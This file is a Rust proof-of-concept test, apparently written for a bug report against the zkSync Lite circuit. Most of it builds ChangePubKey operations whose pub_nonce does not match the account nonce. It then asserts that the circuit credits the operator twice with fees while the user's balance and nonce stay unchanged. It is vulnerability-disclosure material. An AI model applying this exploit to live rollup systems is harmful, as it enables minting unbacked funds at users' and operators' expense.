poc_change_pubkey_fee_credited_without_user_debit_when_pub_nonce_mismatch.rs
(copied verbatim, unedited — runs inside the zkSync Lite repo: https://github.com/matter-labs/zksync)

use num::{BigUint, ToPrimitive};
use zksync_crypto::franklin_crypto::bellman::pairing::bn256::{Bn256 as Engine, Fr};
use zksync_crypto::franklin_crypto::bellman::Circuit;
use zksync_crypto::franklin_crypto::circuit::test::TestConstraintSystem;
use zksync_crypto::franklin_crypto::bellman::pairing::ff::Field;
use zksync_crypto::{
    circuit::{
        account::{Balance as CircuitBalance, CircuitAccount, CircuitAccountTree},
        utils::{append_be_fixed_width, le_bit_vector_into_field_element},
    },
    params::{
        self as params,
        ACCOUNT_ID_BIT_WIDTH, CHUNK_BIT_WIDTH, ETH_ADDRESS_BIT_WIDTH, FEE_EXPONENT_BIT_WIDTH,
        FEE_MANTISSA_BIT_WIDTH, NEW_PUBKEY_HASH_WIDTH, NONCE_BIT_WIDTH, TOKEN_BIT_WIDTH,
        TX_TYPE_BIT_WIDTH,
    },
    primitives::FloatConversions,
};
use zksync_state::state::CollectedFee;
use zksync_test_account::ZkSyncAccount;
use zksync_types::{
    operations::ChangePubKeyOp,
    tx::{ChangePubKeyType, TimeRange},
    Account, AccountId, Address, BlockNumber, Nonce, TokenId,
};

use zksync_crypto::circuit::utils::eth_address_to_fr;
use zksync_circuit::{
    account::AccountWitness,
    circuit::ZkSyncCircuit,
    operation::{Operation, OperationArguments, OperationBranch, OperationBranchWitness, SignatureData},
    witness::utils::{fr_from, get_audits, SigDataInput, WitnessBuilder},
};
use zksync_circuit::witness::utils::fr_into_u32_low;

fn build_change_pubkey_pubdata_bits(
    account_id: AccountId,
    new_pubkey_hash: Fr,
    eth_addr_fr: Fr,
    pub_nonce_fr: Fr,
    fee_token: TokenId,
    fee_packed_fr: Fr,
) -> Vec<bool> {
    let mut pubdata_bits = vec![];
    append_be_fixed_width(
        &mut pubdata_bits,
        &fr_from(ChangePubKeyOp::OP_CODE),
        TX_TYPE_BIT_WIDTH,
    );
    append_be_fixed_width(&mut pubdata_bits, &fr_from(*account_id), ACCOUNT_ID_BIT_WIDTH);
    append_be_fixed_width(&mut pubdata_bits, &new_pubkey_hash, NEW_PUBKEY_HASH_WIDTH);
    append_be_fixed_width(&mut pubdata_bits, &eth_addr_fr, ETH_ADDRESS_BIT_WIDTH);
    append_be_fixed_width(&mut pubdata_bits, &pub_nonce_fr, NONCE_BIT_WIDTH);
    append_be_fixed_width(&mut pubdata_bits, &fr_from(*fee_token), TOKEN_BIT_WIDTH);
    append_be_fixed_width(
        &mut pubdata_bits,
        &fee_packed_fr,
        FEE_MANTISSA_BIT_WIDTH + FEE_EXPONENT_BIT_WIDTH,
    );

    let total_bits = ChangePubKeyOp::CHUNKS * CHUNK_BIT_WIDTH;
    pubdata_bits.resize(total_bits, false);
    pubdata_bits
}

fn pack_pubdata_chunks(pubdata_bits: &[bool]) -> Vec<Fr> {
    pubdata_bits
        .chunks(CHUNK_BIT_WIDTH)
        .map(|chunk| le_bit_vector_into_field_element(&chunk.to_vec()))
        .collect()
}

fn change_pubkey_offset_commitment_bits() -> Vec<bool> {
    let mut commitment = vec![false; ChangePubKeyOp::CHUNKS * 8];
    commitment[7] = true;
    commitment
}

fn build_change_pubkey_ops(
    tree: &CircuitAccountTree,
    user_id: AccountId,
    fee_token: TokenId,
    sig_input: &SigDataInput,
    args: &OperationArguments<Engine>,
    pubdata_chunks: &[Fr],
) -> Vec<Operation<Engine>> {
    let circuit_user = tree
        .get(*user_id)
        .cloned()
        .expect("user must exist in the tree");
    let account_witness = AccountWitness::from_circuit_account(&circuit_user);
    let (account_path, balance_path) = get_audits(tree, *user_id, *fee_token);
    let balance_before = circuit_user
        .subtree
        .get(*fee_token)
        .map(|b| b.value)
        .unwrap_or_else(Fr::zero);

    let branch_witness = OperationBranchWitness {
        account_witness: account_witness.clone(),
        account_path,
        balance_value: Some(balance_before),
        balance_subtree_path: balance_path,
    };
    let branch = OperationBranch {
        address: Some(fr_from(*user_id)),
        token: Some(fr_from(*fee_token)),
        witness: branch_witness,
    };

    let mut ops = Vec::with_capacity(ChangePubKeyOp::CHUNKS);
    for (chunk_idx, pub_chunk) in pubdata_chunks.iter().enumerate() {
        ops.push(Operation {
            new_root: None,
            tx_type: Some(fr_from(ChangePubKeyOp::OP_CODE)),
            chunk: Some(fr_from(chunk_idx as u32)),
            pubdata_chunk: Some(*pub_chunk),
            signer_pub_key_packed: sig_input.signer_pub_key_packed.clone(),
            first_sig_msg: Some(sig_input.first_sig_msg),
            second_sig_msg: Some(sig_input.second_sig_msg),
            third_sig_msg: Some(sig_input.third_sig_msg),
            signature_data: SignatureData {
                r_packed: sig_input.signature.r_packed.clone(),
                s: sig_input.signature.s.clone(),
            },
            args: args.clone(),
            lhs: branch.clone(),
            rhs: branch.clone(),
        });
    }
    ops
}

#[test]
fn poc_change_pubkey_fee_credited_without_user_debit_when_pub_nonce_mismatch() {
    let fee_token = TokenId(0);
    let fee_account_id = AccountId(0);
    let user_id = AccountId(1);
    let block_number = BlockNumber(1);
    let block_timestamp = 0u64;
    let initial_user_balance: u128 = 1_000_000;
    let fee_amount: u128 = 5_000;

    let mut user = ZkSyncAccount::rand();
    user.set_account_id(Some(user_id));

    let mut user_acc = Account::default_with_address(&user.address);
    user_acc.pub_key_hash = user.pubkey_hash;
    user_acc.nonce = Nonce(0);
    user_acc.add_balance(fee_token, &BigUint::from(initial_user_balance));

    use std::str::FromStr;
    let fee_account = Account::default_with_address(
        &Address::from_str("feeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee").unwrap(),
    );

    let mut tree = CircuitAccountTree::new(params::account_tree_depth());
    tree.insert(*fee_account_id, CircuitAccount::from(fee_account.clone()));
    tree.insert(*user_id, CircuitAccount::from(user_acc.clone()));

    let time_range = TimeRange::default();
    let cpk_tx = user.sign_change_pubkey_tx(
        Some(user_acc.nonce),
        false,
        fee_token,
        BigUint::from(fee_amount),
        ChangePubKeyType::ECDSA,
        time_range,
    );
    let cpk_op = ChangePubKeyOp { tx: cpk_tx.clone(), account_id: user_id };
    let sig_input = SigDataInput::from_change_pubkey_op(&cpk_op).expect("sig input");

    let fee_bits = FloatConversions::to_float(
        fee_amount,
        FEE_EXPONENT_BIT_WIDTH,
        FEE_MANTISSA_BIT_WIDTH,
        10,
    )
    .expect("fee pack");
    let fee_packed_fr: Fr = le_bit_vector_into_field_element(&fee_bits);
    let fee_numeric_fr: Fr = fr_from(fee_amount);

    let pub_nonce_mismatch = fr_from(1u32);

    let eth_addr_fr = eth_address_to_fr(&cpk_tx.account);
    let mut args = OperationArguments::<Engine>::default();
    let user_balance_before = tree
        .get(*user_id)
        .unwrap()
        .subtree
        .get(*fee_token)
        .map(|b| b.value)
        .unwrap_or_else(Fr::zero);
    args.a = Some(user_balance_before);
    args.b = Some(fee_numeric_fr);
    args.fee = Some(fee_packed_fr);
    args.new_pub_key_hash = Some(cpk_tx.new_pk_hash.as_fr());
    args.eth_address = Some(eth_addr_fr);
    args.pub_nonce = Some(pub_nonce_mismatch);
    args.valid_from = Some(fr_from(cpk_tx.time_range.unwrap_or_default().valid_from));
    args.valid_until = Some(fr_from(cpk_tx.time_range.unwrap_or_default().valid_until));

    let pubdata_bits = build_change_pubkey_pubdata_bits(
        user_id,
        cpk_tx.new_pk_hash.as_fr(),
        eth_addr_fr,
        pub_nonce_mismatch,
        fee_token,
        fee_packed_fr,
    );
    let pubdata_chunks = pack_pubdata_chunks(&pubdata_bits);
    let offset_commitment = change_pubkey_offset_commitment_bits();

    let ops_one = build_change_pubkey_ops(&tree, user_id, fee_token, &sig_input, &args, &pubdata_chunks);
    let ops_two = build_change_pubkey_ops(&tree, user_id, fee_token, &sig_input, &args, &pubdata_chunks);

    let operator_balance_before = tree
        .get(*fee_account_id)
        .unwrap()
        .subtree
        .get(*fee_token)
        .map(|b| b.value)
        .unwrap_or_else(Fr::zero);
    let user_nonce_before = user_acc.nonce;
    let user_balance_tree_before = tree
        .get(*user_id)
        .unwrap()
        .subtree
        .get(*fee_token)
        .map(|b| b.value)
        .unwrap_or_else(Fr::zero);

    let mut wb = WitnessBuilder::new(&mut tree, fee_account_id, block_number, block_timestamp);

    wb.add_operation_with_pubdata(ops_one, pubdata_bits.clone(), offset_commitment.clone());
    wb.add_operation_with_pubdata(ops_two, pubdata_bits.clone(), offset_commitment.clone());

    let fees = vec![
        CollectedFee { token: fee_token, amount: BigUint::from(fee_amount) },
        CollectedFee { token: fee_token, amount: BigUint::from(fee_amount) },
    ];
    wb.collect_fees(&fees);
    wb.calculate_pubdata_commitment();

    let operator_balance_after = wb
        .account_tree
        .get(*fee_account_id)
        .unwrap()
        .subtree
        .get(*fee_token)
        .map(|b| b.value)
        .unwrap_or_else(Fr::zero);
    let user_balance_tree_after = wb
        .account_tree
        .get(*user_id)
        .unwrap()
        .subtree
        .get(*fee_token)
        .map(|b| b.value)
        .unwrap_or_else(Fr::zero);
    let user_nonce_after_fr = wb
        .account_tree
        .get(*user_id)
        .unwrap()
        .nonce;

    println!("PoC: ChangePubKeyOffchain pub_nonce mismatch allows fee minting");
    println!("- Account nonce (cur.account.nonce): {}", *user_nonce_before);
    println!(
        "- Mismatched pub_nonce in pubdata/op_data: {}",
        1u32
    );
    println!("- Fee amount per op: {}", fee_amount);
    println!("- Number of repeated ops: {}", 2);
    println!(
        "- Operator balance before fees: {}",
        fr_into_u32_low(operator_balance_before) as u128
    );
    println!(
        "- Operator balance after fees: {}",
        fr_into_u32_low(operator_balance_after) as u128
    );
    println!(
        "- User balance before (tree): {}",
        fr_into_u32_low(user_balance_tree_before) as u128
    );
    println!(
        "- User balance after (tree): {}",
        fr_into_u32_low(user_balance_tree_after) as u128
    );
    println!("- Root before fees equals initial root: {}", wb.initial_root_hash == wb.root_before_fees.unwrap());
    println!("- Root after fees differs (operator credited): {}", wb.root_after_fees.unwrap() != wb.root_before_fees.unwrap());

    let circuit: ZkSyncCircuit<'static, Engine> = wb.into_circuit_instance();
    let mut cs = TestConstraintSystem::<Engine>::new();
    circuit.synthesize(&mut cs).expect("circuit synthesis");
    if let Some(err) = cs.which_is_unsatisfied() {
        panic!("Constraint unsatisfied: {}", err);
    }

    let op_before = fr_into_u32_low(operator_balance_before) as u128;
    let op_after = fr_into_u32_low(operator_balance_after) as u128;
    assert_eq!(op_after, op_before + fee_amount * 2, "operator minted fees without user debit");

    let user_before = fr_into_u32_low(user_balance_tree_before) as u128;
    let user_after = fr_into_u32_low(user_balance_tree_after) as u128;
    assert_eq!(user_after, user_before, "user balance unexpectedly changed");
    let user_nonce_after = fr_into_u32_low(user_nonce_after_fr) as u32;
    assert_eq!(user_nonce_after, *user_nonce_before, "user nonce unexpectedly changed");
}
